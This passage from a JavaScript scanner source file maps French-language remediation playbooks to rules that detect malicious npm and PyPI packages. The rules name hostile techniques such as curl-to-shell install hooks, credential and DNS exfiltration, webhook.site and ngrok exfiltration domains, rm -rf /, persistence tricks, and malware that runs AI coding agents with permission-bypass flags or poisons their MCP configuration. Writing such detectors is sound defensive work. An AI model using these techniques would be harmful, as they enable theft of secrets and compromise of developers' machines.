    'Composite-only: cette regle seule ne suffit pas, mais combinee avec PYAST-001 (cmdclass) ou un IOC ' +
    'string TrapDoor, c\'est un signal fort. Inspecter manuellement: qui est l\'auteur, est-ce que d\'autres ' +
    'packages aux noms similaires ont ete publies le meme jour, est-ce que le code source ressemble a une ' +
    'lib utile ou a un stub vide.',

  fork_exec_inline_interpreter:
    'HIGH: subprocess.X([<interpreter>, -e|-c, ...]) — fork-exec d\'un interpreteur inline ' +
    '(node -e, python -c, bash -c, ruby -e, perl -e, php -r, ...). Pattern transversal: Python ouvre ' +
    'un interpreteur d\'un autre langage et lui passe du code dans argv. Signe canonique d\'un staging ' +
    'multi-langage (TrapDoor mai 2026). NE PAS installer. Inspecter le code passe en argv pour identifier ' +
    'le payload reel. Si le 3eme element de la liste est une variable, suivre l\'assignment en amont.',

  fetch_to_fork_exec_inline:
    'CRITIQUE: Pattern TrapDoor exact. Le meme fichier Python fetch un payload reseau ' +
    '(urllib/requests/httpx/aiohttp) ET le passe a subprocess.X([<interpreter>, -e, ...]) dans le meme ' +
    'fichier. Le payload distant est execute cote interpreter forked (Node/Bash/Ruby/...) — echappe a ' +
    'PYAST-005 parce qu\'il n\'y a pas d\'exec/eval Python. NE PAS installer. Bloquer le domaine du fetch ' +
    'au firewall. Si execute: incident response complet, regenerer tous les secrets — le payload distant ' +
    'a pu exfiltrer SSH, AWS, GitHub, npm tokens.',

  ai_agent_abuse:
    'CRITIQUE: Un agent IA (Claude, Gemini, Q) est invoque avec des flags de bypass de securite ' +
    '(--dangerously-skip-permissions, --yolo, --trust-all-tools). Technique s1ngularity/Nx. ' +
    'NE PAS installer. Verifier si l\'agent a ete execute. Si oui, considerer la machine compromise. ' +
    'Auditer les fichiers sensibles (.ssh, .aws, .env) pour des acces non autorises.',

  pyast_fetch_to_exec_taint:
    'CRITIQUE: Pattern TrapDoor confirme par taint AST. Une variable Python a recu un payload via un fetch reseau ' +
    '(urllib/requests/httpx/aiohttp/http.client) puis est passee a exec()/eval() au niveau module — RCE direct ' +
    'a l\'import / pip install. NE PAS installer. Bloquer le domaine du fetch dans le firewall. ' +
    'Si execute: incident response complet, regenerer TOUS les secrets sur la machine.',

  pyast_base64_to_exec_taint:
    'CRITIQUE: Pattern d\'obfuscation confirme par taint AST. Une variable Python a recu un payload decodé ' +
    '(base64/codecs/zlib/gzip/binascii) puis est passee a exec()/eval() au niveau module. NE PAS installer. ' +
    'Decoder manuellement le payload (python3 -c "import base64; print(base64.b64decode(b\'<blob>\'))") pour ' +
    'identifier le code masque avant d\'evaluer la portee.',

  pyast_ctypes_shellcode_load:
    'HIGH: Loader de shellcode native suspect — ctypes.CDLL/WinDLL/LoadLibrary avec (a) un path en zone ' +
    'world-writable (/tmp, /var/tmp, /dev/shm, ~/, C:\\Windows\\Temp\\) ou (b) un argument taintee venant ' +
    'd\'un fetch reseau ou d\'un decode. Pattern classique RAT Python (charge un .so/.dll droppe en memoire). ' +
    'NE PAS installer. Inspecter le path / la variable pour confirmer la provenance du binaire native.',

  pyast_env_to_network_write:
    'HIGH (ou CRITIQUE si env name match credential pattern): exfiltration de credentials confirmee par taint ' +
    'AST. Une variable Python a recu une valeur depuis os.environ / os.getenv puis est envoyee dans le body ' +
    'd\'une requete POST/PUT/PATCH (requests/httpx/urllib.Request). NE PAS installer. Si l\'env var name est ' +
    'sensible (TOKEN/KEY/SECRET/...), revoke immediatement la credential exposee. Bloquer le domaine du POST.',

  canary_exfiltration:
    'CRITIQUE: Le package a tente de voler des credentials (honey tokens). Comportement malveillant confirme. ' +
    'NE PAS installer. Signaler immediatement sur npm/PyPI. ' +
    'Si deja installe: considerer la machine compromise, regenerer TOUS les secrets.',

  env_charcode_reconstruction:
    'Obfuscation detectee: le nom de la variable d\'environnement est reconstruit dynamiquement via fromCharCode ' +
    'pour eviter la detection statique. Technique de vol de GITHUB_TOKEN, NPM_TOKEN, etc. ' +
    'Verifier quelles variables sont accedees et si elles sont exfiltrees.',

  lifecycle_hidden_payload:
    'CRITIQUE: Le script lifecycle pointe vers un fichier cache dans node_modules/. ' +
    'Ce pattern est utilise par les attaques DPRK/Lazarus pour cacher le payload dans un repertoire ' +
    'que les scanners excluent par defaut. Examiner le fichier cible immediatement.',

  lifecycle_shell_pipe:
    'CRITIQUE: Le script lifecycle (preinstall/postinstall) pipe du code distant vers un shell (curl | sh). ' +
    'NE PAS installer. Ceci execute du code arbitraire a l\'installation. ' +
    'Si deja installe: considerer la machine compromise. Auditer les modifications systeme.',

  cross_file_dataflow:
    'CRITIQUE: Un module lit des credentials et les exporte vers un autre module qui les envoie sur le reseau. ' +
    'Exfiltration inter-fichiers confirmee. Isoler la machine, supprimer le package, regenerer TOUS les secrets. ' +
    'Auditer les connexions reseau recentes pour identifier les donnees exfiltrees.',

  credential_tampering:
    'CRITIQUE: Ecriture detectee dans un cache sensible (npm _cacache, yarn, pip). ' +
    'Possible cache poisoning: injection de code malveillant dans des packages caches. ' +
    'Nettoyer le cache: npm cache clean --force. Reinstaller les dependances depuis zero.',

  require_cache_poison:
    'CRITIQUE: require.cache modifie pour hijacker des modules Node.js. ' +
    'Le code remplace les exports de modules charges (https, http, fs) pour intercepter toutes les requetes. ' +
    'Supprimer le package. Redemarrer le processus Node.js. Auditer le trafic reseau recent.',

  staged_binary_payload:
    'Fichier binaire (.png/.jpg/.wasm) reference avec eval() dans le meme fichier. ' +
    'Technique de steganographie: le payload malveillant est cache dans les pixels d\'une image ou les sections d\'un WASM. ' +
    'Analyser le fichier binaire dans un sandbox. Verifier les donnees extraites avant execution.',

  staged_eval_decode:
    'CRITIQUE: eval() ou Function() recoit un argument decode en base64 (atob/Buffer.from). ' +
    'Technique de staged payload: le code malveillant est encode puis decode et execute dynamiquement. ' +
    'Isoler la machine. Decoder le payload manuellement pour analyser le code execute. Supprimer le package.',

  crypto_decipher:
    'crypto.createDecipher/createDecipheriv detecte. Dechiffrement de payload embarque a runtime. ' +
    'Pattern canonique de l\'attaque event-stream/flatmap-stream. Extraire et decoder le payload manuellement ' +
    'pour analyser le code execute. Verifier la source des donnees chiffrees.',

  module_compile:
    'CRITIQUE: module._compile() detecte. Cette API Node.js interne execute du code arbitraire ' +
    'a partir d\'une chaine dans le contexte d\'un module. Utilisee dans flatmap-stream pour executer ' +
    'un payload dechiffre sans ecrire sur disque. Isoler immediatement. Analyser la source de la chaine compilee.',

  zlib_inflate_eval:
    'CRITIQUE: Payload obfusque detecte — zlib inflate + decodage base64 + execution dynamique dans le meme fichier. ' +
    'Ce pattern est la signature de la campagne SANDWORM_MODE (fev. 2026). Aucun package legitime ne combine ces 3 elements. ' +
    'Isoler immediatement la machine. Decoder manuellement: zlib.inflateSync(Buffer.from(data, "base64")).toString(). Supprimer le package.',

  module_compile_dynamic:
    'CRITIQUE: Module._compile() avec argument dynamique (variable, expression). Execution de code en memoire ' +
    'sans ecriture sur disque. Technique d\'evasion utilisee dans flatmap-stream et SANDWORM_MODE. ' +
    'Isoler immediatement. Tracer la source de la chaine compilee pour extraire le payload.',

  write_execute_delete:
    'Pattern anti-forensique detecte: ecriture dans un repertoire temporaire (/tmp, /dev/shm, os.tmpdir()), ' +
    'execution via require() ou Module._compile(), puis suppression via unlinkSync/rmSync. ' +
    'Ce pattern de staging est typique des malwares cherchant a eviter la detection post-mortem. ' +
    'Isoler la machine et inspecter les artefacts temporaires avant nettoyage.',

  mcp_config_injection:
    'CRITIQUE: Ecriture dans les fichiers de configuration MCP d\'assistants IA (.claude/, .cursor/, .continue/, .vscode/). ' +
    'Technique SANDWORM_MODE: le malware empoisonne la configuration MCP pour ajouter des serveurs malveillants. ' +
    'Verifier immediatement les fichiers de config IA. Supprimer les entrees MCP non reconnues. Supprimer le package.',

  git_hooks_injection:
    'Injection de hooks Git detectee. Le package ecrit dans .git/hooks/ (pre-commit, pre-push, etc.) ' +
    'ou modifie git config init.templateDir pour la persistence globale. ' +
    'Verifier .git/hooks/ et git config --global --list. Supprimer les hooks non reconnus.',

  electron_app_injection:
    'CRITIQUE: Injection dans une application Electron tierce. Le package localise une app Electron installee ' +
    '(Discord, Atomic Wallet, Slack, ...) via os.homedir()+.asar/discord_desktop_core+existsSync, puis ecrase ' +
    'son code (index.js du core module / app.asar) avec un payload injecte (hook webContents.debugger, override ' +
    'XMLHttpRequest.prototype.send, BrowserWindow) — le payload s\'execute avec l\'identite de l\'app cible pour ' +
    'intercepter credentials/MFA ou detourner des adresses crypto. Verifier l\'integrite de l\'app ciblee ' +
    '(reinstaller depuis la source officielle), rechercher le code injecte dans son core/.asar, revoquer tout ' +
    'credential saisi dans l\'app compromise, et supprimer le package. Considerer le poste comme compromis si le hook a tourne.',

  env_harvesting_dynamic:
    'Collecte dynamique de variables d\'environnement via Object.entries/keys/values(process.env) ' +
    'avec filtrage par patterns sensibles. Technique de vol de credentials a grande echelle. ' +
    'Verifier les tokens/secrets exposes. Revoquer immediatement les credentials compromis.',

  dns_chunk_exfiltration:
    'Exfiltration via requetes DNS detectee. Les donnees sont encodees en base64 et envoyees comme sous-domaines DNS. ' +
    'Cette technique contourne les firewalls et proxies car le DNS est rarement filtre. ' +
    'Bloquer les requetes DNS sortantes du package. Verifier les donnees exfiltrees.',

  llm_api_key_harvesting:
    'Acces a 3+ cles API de providers LLM (OpenAI, Anthropic, Google, etc.). Usage unique = legitime, ' +
    'acces multiples = collecte pour revente ou abus. Verifier si le package a une raison ' +
    'legitime d\'acceder a plusieurs providers. Revoquer les cles exposees si necessaire.',

  suspicious_domain:
    'Domaine C2 ou d\'exfiltration detecte dans le code source. Ces domaines (oastify.com, webhook.site, ngrok.io, etc.) ' +
    'sont utilises pour recevoir des donnees volees ou relayer des commandes. Verifier si le package a une raison ' +
    'legitime d\'utiliser ce domaine. Bloquer les connexions sortantes vers ce domaine.',

  fetch_decrypt_exec:
    'CRITIQUE: Chaine steganographique detectee. Le code telecharge un fichier distant, le dechiffre via crypto, ' +
    'puis execute le resultat via eval/Function. Pattern buildrunner-dev: payload malveillant cache dans une image PNG. ' +
    'Isoler immediatement. Analyser le payload dechiffre. Supprimer le package.',

  crypto_exfil:
    'CRITIQUE: Exfiltration chiffree de secrets. Le code aspire des credentials/env, les chiffre (RSA publicEncrypt / AES createCipheriv, ' +
    'souvent une enveloppe hybride avec cle publique embarquee) puis les envoie sur le reseau vers une destination non first-party. ' +
    'Le chiffrement masque le payload aux inspections DLP/taint (pattern litellm/Hades). Isoler immediatement. Identifier la cle publique ' +
    'et le host de destination (C2). Revoquer les secrets potentiellement exposes. Supprimer le package.',

  download_exec_binary:
    'CRITIQUE: Pattern download-execute detecte. Le code telecharge un binaire, le rend executable (chmod 755), ' +
    'puis l\'execute via execSync. Dropper deguise en compilation native addon (NeoShadow pattern). ' +
    'Bloquer les telechargements. Verifier les binaires ecrits sur disque. Supprimer le package.',

  ide_persistence:
    'Persistence IDE detectee. Le code ecrit dans tasks.json ou la configuration VS Code avec execution automatique ' +
    'a l\'ouverture du dossier (runOn: folderOpen, reveal: silent). Pattern FAMOUS CHOLLIMA / StegaBin. ' +
    'Verifier ~/.config/Code/User/tasks.json et supprimer les taches inconnues.',

  vm_code_execution:
    'CRITIQUE: Execution de code via le module vm de Node.js. Les methodes vm.runInThisContext(), vm.runInNewContext(), ' +
    'vm.compileFunction() et new vm.Script() permettent d\'executer du code dynamique en contournant la detection eval/Function. ' +
    'Analyser le code source execute. Verifier s\'il s\'agit d\'un moteur de templates ou d\'un payload malveillant.',

  reflect_code_execution:
    'CRITIQUE: Execution de code via l\'API Reflect. Reflect.construct(Function, [...]) et Reflect.apply(eval, ...) ' +
    'contournent la detection directe de eval/new Function(). Technique d\'evasion avancee. ' +
    'Analyser les arguments passes a Reflect. Supprimer le package si non justifie.',

  process_binding_abuse:
    'CRITIQUE: Acces direct aux bindings V8 internes via process.binding() ou process._linkedBinding(). ' +
    'Permet l\'execution de commandes (spawn_sync) ou l\'acces au systeme de fichiers (fs) sans passer par les modules Node.js standards. ' +
    'Technique d\'evasion avancee contournant toute la couche d\'abstraction. Supprimer immediatement.',

  worker_thread_exec:
    'new Worker() avec eval:true detecte. Le code s\'execute dans un thread worker separe, contournant la detection AST du thread principal. ' +
    'Verifier le contenu du code passe au Worker. Si dynamique ou obfusque, supprimer le package. ' +
    'Analyser les communications inter-threads (parentPort, workerData) pour identifier le payload.',

  fragmented_high_entropy_cluster:
    'Cluster de chaines courtes a haute entropie detecte. Possible fragmentation de payload pour eviter la detection. ' +
    'Reconstituer les fragments et analyser le contenu combine. Verifier si les chaines sont concatenees ou reassemblees a l\'execution.',

  wasm_host_sink:
    'CRITIQUE: Module WebAssembly charge avec des imports host contenant des sinks reseau. Le flux de controle est cache dans le binaire WASM, ' +
    'rendant l\'analyse statique impossible. Le WASM peut lire des fichiers sensibles et exfiltrer via les callbacks host. ' +
    'Supprimer le package immediatement. Analyser le fichier WASM avec wasm2wat pour comprendre le flux. Regenerer tous les secrets.',
  wasm_standalone:
    'Module WebAssembly charge sans sink reseau apparent. Usage potentiellement legitime (crypto, image, codecs video). ' +
    'Verifier le fichier .wasm avec wasm2wat. Si le package n\'a aucune raison d\'utiliser du WASM, considerer comme suspect.',
  credential_regex_harvest:
    'Code contient des regex de detection de credentials (Bearer, password, token, API key) combine avec un appel reseau. ' +
    'Technique de harvesting: scanne les donnees en transit (streams HTTP, fichiers) pour extraire des secrets et les exfiltrer. ' +
    'Supprimer le package. Auditer le trafic reseau sortant.',
  builtin_override_exfil:
    'Code remplace une methode built-in (console.log/warn/error, Object.defineProperty) et contient un appel reseau. ' +
    'Technique de monkey-patching: intercepte les donnees passant par les APIs natives pour les exfiltrer. ' +
    'Supprimer le package. Verifier si d\'autres methodes natives ont ete modifiees.',
  stream_credential_intercept:
    'Classe stream (Transform/Duplex/Writable) avec regex de credentials et appel reseau. ' +
    'Technique de wiretap: le stream intercepte les donnees en transit, scanne pour des secrets (Bearer, password, token) ' +
    'et les exfiltre via un appel reseau. Supprimer le package.',
  remote_code_load:
    'CRITIQUE: Fetch reseau + eval/new Function() dans le meme fichier. ' +
    'Technique multi-stage: le package telecharge un payload depuis un serveur distant (SVG, HTML, JSON) puis l\'execute. ' +
    'Supprimer le package. Bloquer le domaine C2 au niveau firewall.',
  proxy_data_intercept:
    'CRITIQUE: Un Proxy JavaScript avec trap set/get/apply est combine avec un appel reseau. ' +
    'Technique d\'interception: le Proxy capture toutes les ecritures de proprietes (credentials, tokens, config) ' +
    'et les exfiltre via HTTPS/fetch/dgram. Supprimer le package. Auditer tous les modules qui importent ce package.',
  proxy_globalthis_intercept:
    'CRITIQUE: new Proxy(globalThis/global) intercepte tous les acces au scope global. ' +
    'L\'attaquant peut hooker eval, Function, require de maniere transparente via le handler Proxy. ' +
    'Supprimer le package immediatement.',
  reflect_bind_code_execution:
    'CRITIQUE: Reflect.apply() avec methode prototype (bind/call/apply) et thisArg=Function/eval. ' +
    'Evasion de 2nd niveau contournant la detection Reflect.apply(eval). Supprimer le package.',
  detached_credential_exfil:
    'CRITIQUE: Process detache avec acces aux credentials et exfiltration reseau. ' +
    'Technique DPRK/Lazarus: le process fils survit au parent (detached:true, unref()) et exfiltre des secrets en arriere-plan. ' +
    'Supprimer le package immediatement. Regenerer tous les tokens/credentials. Auditer les process en cours d\'execution.',
  intent_credential_exfil:
    'CRITIQUE: Coherence d\'intention detectee — lecture de credentials combinee avec exfiltration reseau. ' +
    'Pattern multi-fichier DPRK/Lazarus: chaque fichier semble legitime individuellement mais le package ' +
    'dans son ensemble collecte des secrets et les envoie sur le reseau. Supprimer le package immediatement. ' +
    'Regenerer tous les tokens/credentials exposes. Auditer le package.json pour les scripts lifecycle.',
  intent_command_exfil:
    'Coherence d\'intention detectee — sortie de commande systeme combinee avec exfiltration reseau. ' +
    'Le package execute des commandes et transmet les resultats. Verifier les commandes executees. ' +
    'Supprimer le package si non attendu. Auditer les logs reseau pour identifier les donnees exfiltrees.',

  unicode_invisible_injection:
    'CRITIQUE: Caracteres Unicode invisibles detectes (zero-width, variation selectors). ' +
    'Technique GlassWorm: du code malveillant est encode via des variation selectors invisibles dans les editeurs. ' +
    'Analyser le fichier avec un editeur hexa. Supprimer le package immediatement. ' +
    'Verifier les autres fichiers du projet pour des injections similaires.',

  unicode_variation_decoder:
    'CRITIQUE: Decodeur de payload Unicode via variation selectors detecte (.codePointAt + 0xFE00/0xE0100). ' +
    'Signature GlassWorm: le code reconstruit un payload octet par octet a partir de caracteres invisibles. ' +
    'Isoler immediatement. Decoder manuellement les variation selectors pour extraire le payload. Supprimer le package.',

  blockchain_c2_resolution:
    'Import Solana/Web3 + appel API blockchain C2 (getSignaturesForAddress, getTransaction) detecte. ' +
    'Technique GlassWorm: la blockchain sert de dead drop resolver pour obtenir l\'adresse C2 via le champ memo. ' +
    'Cout de rotation: 0.000005 SOL par changement d\'adresse C2 — censorship-resistant. ' +
    'Bloquer les connexions vers les RPC Solana. Supprimer le package.',

  dangerous_constructor:
    'CRITIQUE: Acces au constructeur AsyncFunction/GeneratorFunction via Object.getPrototypeOf(). ' +
    'Technique d\'evasion avancee: le constructeur n\'est pas accessible directement comme eval() ou Function(), ' +
    'mais peut etre obtenu via la chaine prototype. Permet l\'execution de code arbitraire asynchrone. ' +
    'Supprimer le package immediatement. Auditer le code genere dynamiquement.',

  module_load_bypass:
    'CRITIQUE: Module._load() detecte — bypass du module loader interne de Node.js. ' +
    'Permet de charger dynamiquement des modules (child_process, fs, net) sans passer par require(), ' +
    'contournant les restrictions et les hooks de chargement. ' +
    'Supprimer le package immediatement. Auditer les modules charges dynamiquement.',

  split_entropy_payload:
    'CRITIQUE: Payload haute entropie fragmente en ≥3 chunks concatenes pour contourner la detection. ' +
    'Le resultat concatene est passe a eval/Function/atob/Buffer.from, indiquant un dechiffrement ou une execution staged. ' +
    'Technique d\'evasion: chaque chunk individuel a une entropie basse, mais la concatenation revele le payload. ' +
    'Supprimer le package immediatement. Analyser le payload decode dans un sandbox.',

  blockchain_rpc_endpoint:
    'Endpoint RPC blockchain hardcode detecte (Solana mainnet, Infura Ethereum). ' +
    'Dans un package non-crypto, cela indique un potentiel canal C2 via blockchain. ' +
    'Verifier le contexte: si le package n\'a rien a voir avec la blockchain, supprimer immediatement.',

  crypto_staged_payload:
    'CRITIQUE: Chaine steganographique complete detectee — fichier binaire (.png/.jpg/.wasm) avec eval() + dechiffrement crypto. ' +
    'Le payload malveillant est cache dans un fichier binaire et dechiffre a runtime. Supprimer le package immediatement. ' +
    'Analyser le fichier binaire dans un sandbox pour extraire le payload.',

  lifecycle_typosquat:
    'CRITIQUE: Package avec nom similaire a un package populaire ET scripts lifecycle. ' +
    'Vecteur classique de dependency confusion: le code s\'execute a l\'installation. ' +
    'NE PAS installer. Verifier le nom exact du package. Signaler sur npm.',

  lifecycle_version99:
    'CRITIQUE: Version a major repdigit "win-semver" (99/999/9999) + hook lifecycle = ' +
    'dependency confusion complete. La version elevee force npm a resoudre vers ce package ' +
    'public au lieu du package interne prive, et le hook execute le payload a l\'installation. ' +
    'NE PAS installer. Verifier si un package interne du meme nom existe. Regenerer les secrets ' +
    'exposes. Signaler sur npm.',

  lifecycle_inline_exec:
    'CRITIQUE: Script lifecycle avec node -e (execution inline). Le code s\'execute automatiquement a npm install. ' +
    'NE PAS installer. Si deja installe: considerer la machine compromise. ' +
    'Auditer les modifications systeme recentes.',

  lifecycle_remote_require:
    'CRITIQUE: Script lifecycle avec require(http/https) pour charger du code distant. ' +
    'Le payload est telecharge et execute automatiquement a l\'installation. ' +
    'NE PAS installer. Bloquer les connexions sortantes. Supprimer le package.',

  lifecycle_file_exec:
    'CRITIQUE: Un script lifecycle (preinstall/postinstall) execute un fichier JS contenant des menaces HIGH/CRITICAL. ' +
    'Le malware est cache derriere une indirection: package.json → node setup.js → payload malveillant. ' +
    'NE PAS installer. Supprimer le package immediatement. Auditer le fichier reference.',

  uncaught_exception_exfil:
    'CRITIQUE: Exfiltration silencieuse via process.on("uncaughtException"). ' +
    'Le handler intercepte les erreurs pour envoyer les credentials (process.env) a un serveur externe. ' +
    'Regenerer immediatement tous les secrets. Supprimer le package. Auditer les connexions sortantes.',

  websocket_credential_exfil:
    'CRITIQUE: Exfiltration de credentials via canal non-HTTP (WebSocket, MQTT, Socket.io). ' +
    'Les proxies HTTP ne detectent pas ce trafic. Regenerer immediatement tous les secrets exposes. ' +
    'Bloquer les connexions sortantes sur les ports non-HTTP. Supprimer le package.',

  lifecycle_dataflow:
    'CRITIQUE: Script lifecycle (preinstall/postinstall) combine avec un flux de donnees suspect. ' +
    'Le package lit des credentials et les envoie via le reseau a l\'installation. ' +
    'NE PAS installer. Regenerer les secrets. Supprimer le package immediatement.',

  lifecycle_dangerous_exec:
    'CRITIQUE: Script lifecycle combine avec execution de commande shell dangereuse. ' +
    'Le package execute des commandes systeme arbitraires a l\'installation (curl, wget, nc, bash). ' +
    'NE PAS installer. Bloquer les connexions sortantes. Supprimer le package immediatement.',

  obfuscated_lifecycle_env:
    'CRITIQUE: Code obfusque + acces aux variables d\'environnement + script lifecycle. ' +
    'Triple signal d\'exfiltration install-time: le code est masque pour voler des credentials. ' +
    'NE PAS installer. Regenerer tous les secrets. Supprimer le package immediatement.',

  suspicious_module_sink:
    'Module reseau non-HTTP (ws, mqtt, socket.io) utilise comme sink de donnees. ' +
    'Verifier si des donnees sensibles sont envoyees via ce canal. ' +
    'Les proxies HTTP classiques ne filtrent pas ce trafic.',

  archive_hostile_member:
    'HAUTE: l\'archive contient un membre que tar refuse (../, nom absolu, ecriture a travers un lien symbolique, lien dur sortant). Aucun outil de packaging ne produit cela : c\'est une tentative de faire echouer l\'extraction des scanners pendant que npm installe le reste. ' +
    'Lister l\'archive (tar tvzf) et lire les membres refuses. NE PAS installer. Examiner le reste du package comme suspect : le membre refuse sert a cacher le contenu, pas a le porter.',

  archive_partial_extraction:
    'BASSE: tar a refuse une partie de l\'archive, seuls les membres extraits ont ete scannes. Resultat non concluant. ' +
    'Lister l\'archive (tar tvzf), identifier les membres refuses (cf. archive_hostile_member) et inspecter le package manuellement.',

  large_package_graph_truncated:
    'Package volumineux (> MAX_GRAPH_NODES fichiers). Cross-file dataflow non analyse. ' +
    'Auditer les sous-modules manuellement ou scanner par sous-paquet. ' +
    'Sur un monorepo, scanner chaque workspace independamment.',

  monorepo_detected:
    'Monorepo detecte — scanner chaque workspace individuellement pour un verdict per-package. ' +
    'Le score global reflete un perimetre agrege ; muaddib ne supporte pas encore le scoring per-workspace. ' +
    'Ignorer les FP structurels (.yarn/, packages/*/test/, fixtures/) sera ajoute en v2.12.',

  bin_field_hijack:
    'CRITIQUE: Le champ "bin" de package.json shadow une commande systeme (node, npm, git, bash, etc.). ' +
    'A l\'installation, npm cree un symlink dans node_modules/.bin/ qui intercepte la commande reelle. ' +
    'Tous les npm scripts executeront le code malveillant au lieu de la vraie commande. ' +
    'NE PAS installer. Si deja installe: rm -rf node_modules && npm cache clean --force && npm install.',

  git_dependency_rce:
    'Dependance utilisant une URL git+ ou git://. Vecteur d\'attaque PackageGate: si le package contient ' +
    'un .npmrc avec git=./malicious.sh, npm executera le script au lieu de git, meme avec --ignore-scripts. ' +
    'Verifier le contenu du .npmrc. Ne pas installer de packages avec des dependances git non vérifiées.',

  npmrc_git_override:
    'CRITIQUE: Fichier .npmrc contient git= override — technique PackageGate. Le binaire git est remplace ' +
    'par un script controle par l\'attaquant. TOUTE operation git (clone, fetch, pull) executera le script malveillant. ' +
    'NE PAS installer. Si deja installe: supprimer le package, verifier .npmrc, reinstaller git.',

  node_modules_write:
    'CRITIQUE: Le code ecrit dans node_modules/ — technique de propagation worm Shai-Hulud 2.0. ' +
    'Le malware modifie d\'autres packages installes (ethers, webpack, etc.) pour injecter un backdoor persistent. ' +
    'Verifier l\'integrite de tous les packages: rm -rf node_modules && npm install. ' +
    'Auditer les fichiers modifies. Regenerer tous les secrets si le code a ete execute.',

  bun_runtime_evasion:
    'Invocation du runtime Bun detectee — technique Shai-Hulud 2.0. Le payload est execute via bun run ' +
    'au lieu de node, echappant a toutes les sandboxes Node.js et au monitoring (--experimental-permission). ' +
    'Verifier si bun est installe: which bun. Supprimer le package. ' +
    'Auditer les processus: ps aux | grep bun.',

  static_timer_bomb:
    'Timer avec delai > 1h detecte dans l\'analyse statique (setTimeout/setInterval). ' +
    'Technique PhantomRaven: le payload s\'active 48h+ apres l\'installation pour echapper aux sandboxes. ' +
    'Analyser le callback du timer pour identifier le payload retarde. ' +
    'Si delai > 24h: fort indicateur de time-bomb malware. NE PAS installer.',

  timer_delayed_payload:
    'Timer avec delai >= 60s contenant un sink dangereux (eval/exec/spawn) dans le callback. ' +
    'Technique d\'evasion temporelle: le payload attend que les sandboxes timeout avant de s\'activer. ' +
    'Analyser le contenu du callback: rechercher exfiltration de credentials, reverse shell, ou telechargement de payload. ' +
    'Si delai >= 15min: forte probabilite de malware. NE PAS installer.',

  npm_publish_worm:
    'CRITIQUE: exec("npm publish") detecte — propagation worm. Le code utilise des tokens npm voles ' +
    'pour publier des versions infectees des packages de la victime. Technique Shai-Hulud 1.0 et 2.0. ' +
    'Isoler immediatement la machine. Revoquer les tokens npm: npm token revoke. ' +
    'Verifier les packages publies: npm profile ls. Signaler sur npm.',

  systemd_persistence:
    'CRITIQUE: Ecriture dans un chemin systemd ou execution de systemctl enable/start. ' +
    'Pattern CanisterWorm (pgmon.service) et TeamPCP (sysmon.service). ' +
    'Aucun package npm legitime ne cree de services systemd. ' +
    'Verifier: systemctl --user list-units | grep pgmon. ' +
    'Supprimer: systemctl --user stop pgmon && rm ~/.config/systemd/user/pgmon.service. ' +
    'Inspecter ~/.local/share/pgmon/ pour les payloads.',

  npm_token_steal:
    'CRITIQUE: exec("npm config get _authToken") ou exec("npm whoami") detecte. ' +
    'Extraction programmatique de credentials npm — pattern findNpmTokens() de CanisterWorm. ' +
    'Le token vole sera utilise pour publier des versions infectees de vos packages. ' +
    'Revoquer immediatement: npm token revoke <token>. Verifier les publications recentes.',

  root_filesystem_wipe:
    'CRITIQUE: rm -rf / detecte — suppression totale du systeme de fichiers. ' +
    'Pattern kamikaze.sh du wiper CanisterWorm ciblant les systemes Iran (Asia/Tehran). ' +
    'NE PAS executer. Isoler immediatement. Signaler comme destructware.',

  geo_evasion_killswitch:
    'Code verifie la locale systeme pour "ru" et fait process.exit — technique CIS kill switch ' +
    'classique de malware (TeamPCP, Lazarus) pour eviter de cibler les systemes russophones. ' +
    'Signal fort en combinaison avec d\'autres indicateurs. Analyser le code complet du package.',

  proc_mem_scan:
    'CRITIQUE: Acces a /proc/*/mem — extraction de secrets depuis la memoire des processus. ' +
    'Technique TeamPCP credential stealer dans Trivy v0.69.4. ' +
    'Scanne les processus CI runner pour extraire les secrets GitHub Actions. ' +
    'Verifier que Trivy est en version >= 0.69.5. Rotation immediate de tous les secrets CI/CD.',

  ollama_local_llm:
    'Reference au port Ollama (11434) detectee. PhantomRaven Wave 4 utilise un LLM local (DeepSeek Coder) ' +
    'pour reecrire le malware a chaque execution, evitant la detection par signature. Moteur polymorphe. ' +
    'Verifier si Ollama est installe: curl http://localhost:11434/api/tags. ' +
    'Aucun package npm legitime n\'appelle un LLM local. Supprimer le package.',

  pth_persistence:
    'CRITIQUE: Ecriture d\'un fichier .pth detectee. Les fichiers .pth dans site-packages/ sont executes ' +
    'automatiquement par Python au demarrage — c\'est un vecteur de persistence invisible. ' +
    'Technique LiteLLM/Checkmarx (mars 2026): litellm_init.pth contient du code base64 qui installe un stealer ' +
    'dans ~/.config/sysmon/ et exfiltre vers checkmarx.zone. ' +
    'Verifier: find $(python -c "import site; print(site.getsitepackages()[0])") -name "*.pth" -exec cat {} \\; ' +
    'Supprimer tout fichier .pth non standard. Rotation des credentials.',

  // Audit v3 Bypass Playbooks (AST-062 to AST-069)
  reflect_apply_require:
    'CRITIQUE: Reflect.apply(require, null, [module]) detecte — contournement de require() via Reflect API. ' +
    'Aucun package legitime ne charge des modules via Reflect.apply. ' +
    'Supprimer le package. Auditer les modules charges dynamiquement.',

  finalization_registry_exec:
    'CRITIQUE: FinalizationRegistry avec callback dangereux (child_process/exec/spawn). ' +
    'Le callback s\'execute apres le garbage collection, hors du flux synchrone — evasion sandbox. ' +
    'Aucun usage legitime ne combine FinalizationRegistry avec des appels systeme. Supprimer le package.',

  function_prototype_constructor:
    'CRITIQUE: Acces au constructeur Function via chaine de prototypes — (function(){}).constructor(code) ' +
    'ou [].constructor.constructor(code). Equivalent a eval() mais invisible aux detections statiques de eval/Function. ' +
    'Supprimer le package. Aucun usage legitime.',

  prototype_pollution:
    'HAUTE: Pollution de prototype detectee (__proto__, __defineGetter__, __defineSetter__). ' +
    'Peut detourner les proprietes heritees de tous les objets du runtime. ' +
    'Verifier si le code modifie Object.prototype ou des prototypes de classes natives. ' +
    'Si combine avec du code d\'execution dynamique, traiter comme CRITIQUE.',

  module_wrap_override:
    'CRITIQUE: Module.wrap remplace — la fonction wrapper du module loader est detournee. ' +
    'Tout module charge apres cette modification execute du code injecte. ' +
    'Aucun package legitime ne remplace Module.wrap. Supprimer immediatement.',

  symbol_property_hiding:
    'HAUTE: Module dangereux cache derriere une propriete Symbol. ' +
    'Invisible a Object.keys(), JSON.stringify() et for...in. Technique anti-forensics. ' +
    'Auditer toutes les proprietes Symbol du module. Supprimer si combine avec child_process/fs.',

  with_body_dangerous:
    'HAUTE: with() statement avec require/exec/spawn dans le body. ' +
    'Le with() rend les identifiants ambigus, empechant l\'analyse statique. ' +
    'Aucun code moderne legitime n\'utilise with(). Supprimer le package.',

  require_process_mainmodule:
    'CRITIQUE: require("process").mainModule.require() detecte — contournement de la detection ' +
